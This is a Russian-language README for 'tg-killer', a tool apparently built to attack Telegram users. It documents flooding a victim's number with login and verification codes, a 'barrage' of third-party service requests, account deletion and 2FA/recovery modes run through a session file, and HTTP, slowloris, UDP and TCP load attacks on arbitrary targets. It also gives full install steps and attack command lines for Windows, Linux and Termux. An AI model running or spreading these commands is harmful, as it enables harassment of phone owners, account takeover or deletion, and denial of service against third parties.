# tg-killer

Компактная рабочая сборка: **4 модуля Python**, без мусорных отчётов, тестовых файлов и кэшей. Всё нужное (проверенные api-пары, DC, отпечатки, каталог сервисов) вшито в код; внешние `api_pairs.txt`, `services.json` и `proxy_cache.json` подхватываются автоматически, если положить их рядом.

## Установка

### Windows

```powershell
git clone https://github.com/Zernokladovki/tg-killer.git
cd tg-killer
powershell -NoProfile -ExecutionPolicy Bypass -File .\install.ps1
.\run.bat +79991234567 --dry-run
```

### Linux / macOS

```bash
git clone https://github.com/Zernokladovki/tg-killer.git
cd tg-killer
chmod +x install.sh run.sh
./install.sh
./run.sh +79991234567 --dry-run
```

### Android Termux

```bash
pkg install -y git
git clone https://github.com/Zernokladovki/tg-killer.git
cd tg-killer
chmod +x install.sh run.sh
./install.sh
./run.sh +79991234567 --dry-run
```

`install.sh` сам ставит Python через `pkg`, создаёт venv (или падает на `--user`, если venv недоступен), ставит `requirements.txt` и выполняет `--selftest`. `install.ps1` делает то же на Windows с Python 3.12.

Вручную:

```powershell
py -3.12 -m venv .venv
.\.venv\Scripts\python.exe -m pip install -r requirements.txt
.\.venv\Scripts\python.exe killer.py --selftest
```

## Четыре файла

| Файл | Роль |
|---|---|
| `killer.py` | CLI, оркестрация фаз, `--dry-run`, `--selftest`, `--report`, вызов stress |
| `mt.py` | MTProto `SessionSniper` (`auth.sendCode`, ротация api/DC/транспорта, SignIn-фаза), режимы `site` / `login` / `mix` / `delete` / `2fa` / `auth` / `recover`, работа с `account.session` |
| `web.py` | api-пары, DC, отпечатки UA и Telegram, `phone_pack`, `ProxyPool`, `AdaptiveLimiter`, `HostGate`, `ServiceBarrage` по каталогу сервисов |
| `stress.py` | нагрузочные режимы `http` / `slow` / `udp` / `tcp` с TLS-ротацией, keep-alive и прокси |

## Запуск

```powershell
# проверка сборки
.\.venv\Scripts\python.exe killer.py --selftest

# план без сети: MT + web
.\.venv\Scripts\python.exe killer.py +79991234567 --dry-run

# полный прогон: MTProto + веб-фаза
.\.venv\Scripts\python.exe killer.py +79991234567 --hits 10 --rounds 1 --workers 4

# только MTProto, с SignIn-фазой
.\.venv\Scripts\python.exe killer.py +79991234567 --mt-only --hits 20 --code-phase

# только веб-фаза
.\.venv\Scripts\python.exe killer.py +79991234567 --svc-only --rounds 2 --host-limit 6

# список номеров из файла
.\.venv\Scripts\python.exe killer.py --phones numbers.txt --hits 5

# режимы авторизации
.\.venv\Scripts\python.exe killer.py --auth-mode site  --phone +79991234567 --hits 20
.\.venv\Scripts\python.exe killer.py --auth-mode login --phone +79991234567 --hits 20
.\.venv\Scripts\python.exe killer.py --auth-mode mix   --phone +79991234567 --hits 10
.\.venv\Scripts\python.exe killer.py --auth-mode 2fa   --hits 3
.\.venv\Scripts\python.exe killer.py --auth-mode delete --hits 3

# нагрузка
.\.venv\Scripts\python.exe killer.py --stress http https://target/path -c 200 -d 60
.\.venv\Scripts\python.exe stress.py slow https://target -c 200 -d 60
.\.venv\Scripts\python.exe stress.py udp 1.2.3.4:443 -c 100 -d 60
```

На Linux / Termux те же команды через `./run.sh`:

```bash
./run.sh --selftest
./run.sh +79991234567 --dry-run
./run.sh +79991234567 --hits 10 --rounds 1
./run.sh --auth-mode site --phone +79991234567 --hits 20
./run.sh --stress http https://target/path -c 200 -d 60
```

Отчёты по умолчанию **не создаются**; нужный JSON пишется только по `--report path.json`.

## Опциональные данные рядом со скриптами

- `api_pairs.txt` — строки `api_id:api_hash`, добавляются к вшитым проверенным парам (`--proxy-file` задаёт путь явно).
- `services.json` — список эндпоинтов `[{"url","method","tag","kind","form"|"json"}]`, заменяет встроенный каталог.
- `proxy_cache.json` — `{"http": [[host, port, user, pass]], "socks": ["socks5://..."], "mt": [[host, port, secret]]}` (`--cache` задаёт путь).
- `account.session` — Telethon-сессия для режимов `delete`, `2fa`, `auth`, `recover`. В публичную сборку сессии не входят.

## Обновления

- Добавили много багов, убрали работающие функции чтобы жизнь малиной не казалась.

---

made by сомалиец и deepseek v4.1
